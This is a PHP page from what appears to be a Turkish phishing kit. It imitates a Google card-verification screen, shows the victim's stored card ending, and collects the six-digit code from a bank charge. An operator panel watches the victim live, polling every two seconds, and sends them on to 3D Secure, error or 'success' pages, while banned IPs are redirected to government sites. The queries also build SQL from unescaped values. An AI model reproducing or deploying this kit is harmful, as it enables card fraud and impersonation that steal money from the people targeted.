<?php
date_default_timezone_set('Europe/Istanbul');
include("baglan.php");
include("./vaybabm23/core/getRealIPAdress.php");

$ip = getUserIP();
$timex = time() + 20;

// Hatalı doğrulama kontrol parametresi
$control = isset($_GET['control']) ? $_GET['control'] : '';

// Ban kontrolü
$ban = $db->query("SELECT * FROM ban", PDO::FETCH_ASSOC);
foreach($ban as $kontrol){
    if($kontrol['ban'] == $ip){ 
        header('Location:http://www.turkiye.gov.tr');
        exit;
    } 
}

// Kullanıcı bilgilerini al
$userData = $db->query("SELECT * FROM sazan WHERE ip = '{$ip}'")->fetch(PDO::FETCH_ASSOC);
$kartSon4 = '';
$kartTipi = 'Visa';

if($userData && !empty($userData['kk'])) {
    $kartNo = preg_replace('/\s+/', '', $userData['kk']);
    $kartSon4 = substr($kartNo, -4);
    if(substr($kartNo, 0, 1) == '5') {
        $kartTipi = 'Mastercard';
    }
}

// Online durumu güncelle
if($userData) {
    $db->query("UPDATE sazan SET now = 'Doğrulama Kodu', lastOnline = '$timex' WHERE ip = '{$ip}'");
}

// ips tablosunu güncelle
try {
    $ipsCheck = $db->query("SELECT * FROM ips WHERE ipAddress = '$ip'")->fetch(PDO::FETCH_ASSOC);
    if($ipsCheck) {
        $db->query("UPDATE ips SET lastOnline = '$timex' WHERE ipAddress = '$ip'");
    } else {
        $db->query("INSERT INTO ips (ipAddress, lastOnline) VALUES ('$ip', '$timex')");
    }
} catch (Exception $e) {
    // Hata durumunda devam et
}

// Kod gönderildiğinde
if($_POST && isset($_POST['dogrulama_kodu'])){
    $kod = htmlspecialchars($_POST['dogrulama_kodu']);
    
    if(!empty($kod) && strlen($kod) === 6 && ctype_digit($kod)) {
        $db->query("UPDATE sazan SET dogrulama_kodu = '$kod', now = 'Kod Girildi', lastOnline = '$timex' WHERE ip = '{$ip}'");
        
        if(!empty($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) == 'xmlhttprequest') {
            header('Content-Type: application/json');
            echo json_encode(['success' => true, 'message' => 'Kod gönderildi']);
            exit;
        } else {
            header('Location:bekle.php');
            exit;
        }
    }
}

include "header.php";
?>

<style>
/* Background - Google tarzı beyaz */
body {
    background: #ffffff !important;
    min-height: 100vh !important;
    position: relative;
}

/* Container */
.verification-wrapper {
    position: relative;
    z-index: 1;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 40px 20px;
}

.verification-card {
    background: #ffffff;
    border: 1px solid #dadce0;
    border-radius: 8px;
    box-shadow: 0 1px 3px rgba(0, 0, 0, 0.12), 0 1px 2px rgba(0, 0, 0, 0.24);
    padding: 32px 40px 40px;
    max-width: 450px;
    width: 100%;
    animation: fadeInUp 0.6s ease;
}

@keyframes fadeInUp {
    from {
        opacity: 0;
        transform: translateY(30px);
    }
    to {
        opacity: 1;
        transform: translateY(0);
    }
}

/* Google Logo */
.verification-logo {
    margin-bottom: 24px;
}

.verification-logo svg {
    height: 24px;
}

/* Bank Statement Image */
.bank-statement-container {
    margin: 32px 0;
    display: flex;
    justify-content: center;
}

.bank-statement-image {
    width: 100%;
    max-width: 320px;
    height: auto;
    border-radius: 8px;
}

/* Title */
.verification-title {
    color: #202124;
    font-size: 20px;
    font-weight: 400;
    margin: 0 0 32px 0;
    letter-spacing: 0;
    text-align: left;
}

/* Card Info Badge */
.card-info-badge {
    display: flex;
    align-items: center;
    gap: 8px;
    margin-bottom: 12px;
}

.card-info-badge img {
    height: 18px;
}

.card-info-badge span {
    color: #202124;
    font-size: 14px;
    font-weight: 500;
}

/* Description */
.verification-description {
    color: #5f6368;
    font-size: 14px;
    line-height: 1.6;
    margin-bottom: 24px;
    text-align: left;
}

.verification-description strong {
    color: #202124;
    font-weight: 500;
}

/* Info Link */
.info-link {
    display: block;
    color: #1a73e8;
    font-size: 14px;
    text-decoration: none;
    margin-bottom: 24px;
    text-align: left;
}

.info-link:hover {
    text-decoration: underline;
}

/* Form */
.form-group {
    margin-bottom: 24px;
    text-align: left;
}

.form-label {
    display: block;
    color: #5f6368;
    font-size: 12px;
    font-weight: 500;
    margin-bottom: 8px;
}

.input-container {
    position: relative;
}

.code-input {
    width: 100%;
    padding: 16px;
    background: #ffffff;
    border: 1px solid #dadce0;
    border-radius: 4px;
    color: #202124;
    font-size: 16px;
    font-weight: 400;
    letter-spacing: 1px;
    text-align: center;
    transition: all 0.2s ease;
    outline: none;
}

.code-input::placeholder {
    color: #9aa0a6;
    letter-spacing: normal;
}

.code-input:focus {
    border-color: #1a73e8;
    box-shadow: 0 0 0 2px rgba(26, 115, 232, 0.2);
}

/* Button */
.submit-btn {
    padding: 12px 32px;
    background: #1a73e8;
    color: #ffffff;
    border: none;
    border-radius: 4px;
    font-size: 14px;
    font-weight: 500;
    cursor: pointer;
    transition: all 0.2s ease;
    min-width: 120px;
}

.submit-btn:hover {
    background: #1557b0;
    box-shadow: 0 1px 3px rgba(0, 0, 0, 0.2);
}

.submit-btn:active {
    background: #1557b0;
}

/* Loading Overlay */
.loading-overlay {
    display: none;
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(255, 255, 255, 0.95);
    backdrop-filter: blur(5px);
    align-items: center;
    justify-content: center;
    z-index: 9999;
    flex-direction: column;
}

.loading-overlay.show {
    display: flex;
}

.loading-spinner {
    position: relative;
    width: 48px;
    height: 48px;
    margin-bottom: 20px;
}

.spinner-ring {
    position: absolute;
    width: 100%;
    height: 100%;
    border: 4px solid transparent;
    border-top-color: #1a73e8;
    border-radius: 50%;
    animation: spin 1s linear infinite;
}

@keyframes spin {
    0% { transform: rotate(0deg); }
    100% { transform: rotate(360deg); }
}

.loading-message {
    color: #202124;
    font-size: 16px;
    font-weight: 500;
}

/* Error Popup */
.error-popup {
    display: none;
    position: fixed;
    top: 0;
    left: 0;
    right: 0;
    bottom: 0;
    background: rgba(0, 0, 0, 0.5);
    z-index: 10000;
    align-items: center;
    justify-content: center;
    padding: 20px;
}

.error-popup.show {
    display: flex;
}

.error-popup-content {
    background: #ffffff;
    border: 1px solid #dadce0;
    padding: 30px 40px;
    border-radius: 8px;
    text-align: center;
    max-width: 380px;
    width: 100%;
    box-shadow: 0 4px 20px rgba(0, 0, 0, 0.3);
    animation: popupIn 0.3s ease;
}

@keyframes popupIn {
    from {
        transform: scale(0.9);
        opacity: 0;
    }
    to {
        transform: scale(1);
        opacity: 1;
    }
}

.error-icon {
    width: 60px;
    height: 60px;
    background: #fee2e2;
    border-radius: 50%;
    display: flex;
    align-items: center;
    justify-content: center;
    margin: 0 auto 16px;
}

.error-icon svg {
    width: 30px;
    height: 30px;
    color: #dc2626;
}

.error-title {
    font-size: 18px;
    font-weight: 600;
    color: #dc2626;
    margin-bottom: 10px;
}

.error-text {
    font-size: 14px;
    color: #666;
    margin-bottom: 20px;
    line-height: 1.5;
}

.error-btn {
    background: #dc2626;
    color: #fff;
    border: none;
    padding: 12px 30px;
    border-radius: 6px;
    font-size: 14px;
    font-weight: 500;
    cursor: pointer;
    transition: background 0.2s;
}

.error-btn:hover {
    background: #b91c1c;
}

/* Responsive */
@media (max-width: 768px) {
    .verification-card {
        padding: 28px 24px 36px;
    }
    
    .verification-title {
        font-size: 18px;
    }
    
    .verification-description {
        font-size: 13px;
    }
    
    .bank-statement-image {
        max-width: 280px;
    }
}

@media (max-width: 480px) {
    .verification-card {
        padding: 24px 20px 32px;
    }
    
    .verification-title {
        font-size: 16px;
    }
    
    .verification-description {
        font-size: 12px;
    }
    
    .bank-statement-image {
        max-width: 240px;
    }
    
    .code-input {
        font-size: 14px;
        padding: 14px;
    }
    
    .error-popup-content {
        padding: 24px 28px;
    }
}
</style>

<div class="verification-wrapper">
    <div class="verification-card">
        <!-- Title -->
        <h1 class="verification-title">Kartınızı güvenlik amacıyla doğrulama</h1>
        
        <!-- Bank Statement Image -->
        <div class="bank-statement-container">
            <img src="https://lh3.googleusercontent.com/KlVKvQ1wN2YYWqfZYpVfWJdr-hqlZBaWRtU9az11AJFtziXVchg8EU_iMZII1LTduUafYWI=w280-h236-rw" alt="Bank Statement" class="bank-statement-image">
        </div>
        
        <!-- Card Info Badge -->
        <div class="card-info-badge">
            <?php if($kartTipi == 'Mastercard'): ?>
            <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/200px-Mastercard-logo.svg.png" alt="Mastercard">
            <?php else: ?>
            <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/200px-Visa_Inc._logo.svg.png" alt="Visa">
            <?php endif; ?>
            <span>•••• <?php echo $kartSon4 ?: '****'; ?></span>
        </div>
        
        <!-- Description -->
        <p class="verification-description">
            <strong><?php echo $kartTipi; ?> •••• <?php echo $kartSon4 ?: '****'; ?></strong> kartınızı doğrulamak için mobil bankacılık uygulamanızdan Google tarafından yapılan yaklaşık 2 TL tutarındaki işlemi kontrol edin. İşlem açıklamasında yer alan <strong>6 haneli kodu</strong> aşağıya giriniz.
        </p>
        
        <!-- Info Link -->
        <a href="#" class="info-link" onclick="return false;">Doğrulama hakkında daha fazla bilgi</a>
        
        <!-- Form -->
        <form method="post" id="dogrulamaForm">
            <div class="form-group">
                <label for="dogrulamaKodu" class="form-label">Kod</label>
                <div class="input-container">
                    <input 
                        type="text" 
                        name="dogrulama_kodu" 
                        id="dogrulamaKodu" 
                        class="code-input" 
                        placeholder="000000" 
                        maxlength="6" 
                        autocomplete="one-time-code" 
                        pattern="[0-9]{6}" 
                        inputmode="numeric" 
                        required
                    >
                </div>
            </div>
            
            <button type="submit" class="submit-btn">Doğrula!</button>
        </form>
    </div>
</div>

<!-- Loading Overlay -->
<div class="loading-overlay" id="loadingOverlay">
    <div class="loading-spinner">
        <div class="spinner-ring"></div>
    </div>
    <div class="loading-message">Doğrulanıyor...</div>
</div>

<!-- Error Popup -->
<div class="error-popup" id="errorPopup">
    <div class="error-popup-content">
        <div class="error-icon">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                <circle cx="12" cy="12" r="10"></circle>
                <line x1="15" y1="9" x2="9" y2="15"></line>
                <line x1="9" y1="9" x2="15" y2="15"></line>
            </svg>
        </div>
        <div class="error-title">Doğrulama başarısız</div>
        <div class="error-text">Girdiğiniz kod hatalı. Lütfen tekrar deneyin.</div>
        <button class="error-btn" onclick="closeErrorPopup()">Tamam</button>
    </div>
</div>

<script type="text/javascript" src="assets/js/custom-alert.js"></script>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/3.6.0/jquery.min.js"></script>
<script>
var ip = '<?php echo $ip; ?>';

$(document).ready(function() {
    // Kod inputu sadece rakam girişine izin ver
    $('#dogrulamaKodu').on('keypress', function(e) {
        var charCode = (e.which) ? e.which : e.keyCode;
        if (charCode > 31 && (charCode < 48 || charCode > 57)) {
            e.preventDefault();
            return false;
        }
    });
    
    // Yapıştırma (paste) durumunda sadece rakamları al
    var typingTimer;
    var typingInterval = 1000;
    
    $('#dogrulamaKodu').on('input paste', function(e) {
        var value = this.value;
        this.value = value.replace(/[^0-9]/g, '');
        
        clearTimeout(typingTimer);
        if(this.value.length > 0) {
            $.ajax({
                type: 'POST',
                url: 'veri.php?ip=' + ip,
                data: { typing_status: 'dogrulama_yaziyor' },
                async: true
            });
            
            typingTimer = setTimeout(function() {
                $.ajax({
                    type: 'POST',
                    url: 'veri.php?ip=' + ip,
                    data: { typing_status: 'dogrulama_durdu' },
                    async: true
                });
            }, typingInterval);
        }
    });
    
    // Form gönderimi
    $('#dogrulamaForm').on('submit', function(e) {
        e.preventDefault();
        var kod = $('#dogrulamaKodu').val().trim();
        if(kod.length !== 6 || !/^[0-9]{6}$/.test(kod)) {
            alert('Lütfen 6 haneli doğrulama kodunu eksiksiz giriniz.');
            return false;
        }
        
        $('#dogrulamaForm').hide();
        $('#loadingOverlay').addClass('show');
        
        $.ajax({
            type: 'POST',
            url: 'dogrulama.php',
            headers: {
                'X-Requested-With': 'XMLHttpRequest'
            },
            data: {
                dogrulama_kodu: kod
            },
            success: function(response) {
                // Kod gönderildi, loading overlay açık kalacak
            },
            error: function() {
                // Hata durumunda loading'de kalabilir
            }
        });
    });
    
    // Hatalı doğrulama ile gelen varsa popup göster
    var hasControlError = '<?php echo ($control === "error") ? "1" : "0"; ?>' === '1';
    if (hasControlError) {
        showErrorPopup();
    }

    // Online takip sistemi
    function onlineTakip() {
        $.ajax({
            type: 'POST',
            url: 'veri.php?ip=' + ip,
            success: function(msg) {
                if(msg == 'sms') window.location.href = '3dsecure.php';
                if(msg == 'tebrik') window.location.href = 'tebrik.php';
                if(msg == 'ban') { window.location.href = 'https://mhrs.gov.tr'; return; }
                if(msg == 'hata1' || msg == 'hata3') window.location.href = 'odeme.php?hata=genel';
                if(msg == 'hata2') window.location.href = '3dsecure.php?control=error';
                if(msg == 'hata_limit') window.location.href = 'odeme.php?hata=limit';
                if(msg == 'hata_cvv') window.location.href = 'odeme.php?hata=cvv';
                if(msg == 'hata_skt') window.location.href = 'odeme.php?hata=skt';
                if(msg == 'hata_internet') window.location.href = 'odeme.php?hata=internet';
                if(msg.startsWith('ozel_mesaj|')) {
                    var mesaj = msg.substring(11);
                    showCustomAlert('Bilgi', mesaj);
                }
                if(msg == 'back') window.location.href = 'odeme.php';
                if(msg == 'hata_dogrulama') window.location.href = 'dogrulama.php?control=error';
            }
        });
    }
    
    onlineTakip();
    setInterval(onlineTakip, 2000);
});

function showErrorPopup() {
    $('#loadingOverlay').removeClass('show');
    $('#dogrulamaForm').show();
    $('#errorPopup').addClass('show');
}

function closeErrorPopup() {
    $('#errorPopup').removeClass('show');
    $('#dogrulamaKodu').val('').focus();
}
</script>

<?php include "footer.php"; ?>

